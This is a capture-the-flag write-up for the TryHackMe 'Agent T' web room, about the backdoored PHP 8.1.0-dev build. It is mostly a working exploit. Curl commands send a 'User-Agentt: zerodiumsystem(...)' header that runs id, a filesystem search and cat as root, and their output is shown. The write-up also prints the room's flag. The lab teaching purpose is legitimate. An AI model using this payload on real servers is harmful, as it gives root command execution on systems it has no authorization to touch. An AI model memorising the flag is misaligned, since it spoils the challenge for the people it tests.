# Agent T — TryHackMe Writeup

**Challenge:** Agent T  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/agentt](https://tryhackme.com/room/agentt)  
**Target OS:** Linux  
**Solver:** zham

**Flags:**
- Flag: `flag{4127d0530abf16d6d23973e3df8dbecb}`

---

## Description

"Something seems a little off with the server."

A web challenge where the target is running a backdoored version of PHP. The HTTP response headers reveal the vulnerable PHP version, which contains a hardcoded RCE backdoor triggered by a malicious request header. The goal is to exploit it to read the flag from the filesystem.

---

## Prerequisites

- Kali Linux
- TryHackMe AttackBox
- Tools: `curl`

---

## Step 1: Inspect the HTTP Response Headers

The hint says: "Look closely at the HTTP headers when you request the first page..."

```bash
curl -I http://10.48.134.11
```

**Result:**

```
HTTP/1.1 200 OK
Host: 10.48.134.11
Date: Sat, 14 Mar 2026 23:15:56 GMT
Connection: close
X-Powered-By: PHP/8.1.0-dev
Content-type: text/html; charset=UTF-8
```

✅ Vulnerable version found: `PHP/8.1.0-dev`

This is a known backdoored PHP build. In 2021, an attacker injected malicious code into the PHP source repository. The backdoor executes system commands when a specially crafted `User-Agentt` header (double `t`) prefixed with `zerodiumsystem` is sent.

---

## Step 2: Verify Remote Code Execution

Test the backdoor with the `id` command to confirm RCE:

```bash
curl -s http://10.48.134.11 -H "User-Agentt: zerodiumsystem('id');"
```

**Result:**

```
uid=0(root) gid=0(root) groups=0(root)
```

✅ RCE confirmed — running as root.

---

## Step 3: Locate the Flag

```bash
curl -s http://10.48.134.11 -H "User-Agentt: zerodiumsystem('find / -name flag* 2>/dev/null');"
```

**Result (relevant line):**

```
/flag.txt
```

✅ Flag file found at `/flag.txt`

---

## Step 4: Read the Flag

```bash
curl -s http://10.48.134.11 -H "User-Agentt: zerodiumsystem('cat /flag.txt');" | head -1
```

**Result:**

```
flag{4127d0530abf16d6d23973e3df8dbecb}
```

✅ **Flag: `flag{4127d0530abf16d6d23973e3df8dbecb}`**

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | `/flag.txt` via PHP RCE backdoor | `flag{4127d0530abf16d6d23973e3df8dbecb}` |

---

## Attack Chain Summary

```
curl -I → X-Powered-By: PHP/8.1.0-dev
   ↓
Known backdoor: User-Agentt: zerodiumsystem(...)
   ↓
RCE confirmed as root (uid=0)
   ↓
find / -name flag* → /flag.txt
   ↓
cat /flag.txt | head -1 → flag{4127d0530abf16d6d23973e3df8dbecb}
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl -I` | Fetch HTTP response headers to identify PHP version |
| `curl -H` | Send malicious header to trigger the backdoor RCE |

---

## Key Takeaways

1. **Always check HTTP response headers** — `X-Powered-By` can reveal the exact software version running on the server
2. **Known CVEs matter** — `PHP/8.1.0-dev` is a supply-chain backdoor, not just an outdated version
3. **The backdoor uses a misspelled header** — `User-Agentt` (double `t`) is intentional
4. **Running as root = game over** — no privilege escalation needed when the web server itself runs as root
5. **Filter your output** — use `| head -1` or `| grep "flag{"` to cleanly extract the flag from noisy HTML responses
